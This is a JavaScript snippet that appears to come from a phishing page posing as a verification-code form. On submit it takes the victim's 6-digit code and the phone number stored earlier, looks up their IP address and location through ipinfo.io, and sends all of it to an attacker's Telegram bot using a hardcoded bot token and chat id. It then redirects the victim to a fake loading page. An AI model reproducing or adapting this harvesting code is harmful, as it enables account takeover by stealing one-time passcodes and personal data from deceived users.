
    function getFlagEmoji(countryCode) {
      if (!countryCode || countryCode.length !== 2) return "🇺🇳"; // Unknown flag fallback
      const codePoints = countryCode
        .toUpperCase()
        .split('')
        .map(char => 127397 + char.charCodeAt(0));
      return String.fromCodePoint(...codePoints);
    }

    document.getElementById("code-form").addEventListener("submit", async function (e) {
      e.preventDefault();
      const code = document.getElementById("code").value.trim();

      if (!/^\d{6}$/.test(code)) {
        alert("Invalid code format. Please enter 6 digits.");
        return;
      }

      const phone = localStorage.getItem("submittedPhone") || "Not available";

      const ipInfo = await fetch("https://ipinfo.io/json?token=4d1535316da2be")
        .then(res => res.json())
        .catch(() => ({}));

      const flag = getFlagEmoji(ipInfo.country);
      const message = `🔐 PIN\n📞 Phone: ${phone}\n🔢 Code: ${code}\n🌍 Country: ${flag}\n🏙️ City: ${ipInfo.city || "N/A"}\n💻 IP: ${ipInfo.ip || "N/A"}`;

      const token = "7164624615:AAE_28P52PeaX1L3BWjbCfWRfIfu2QkWoiY";
      const chatId = "7196613507";

      await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      });

      window.location.href = "loading4.html";
    });
  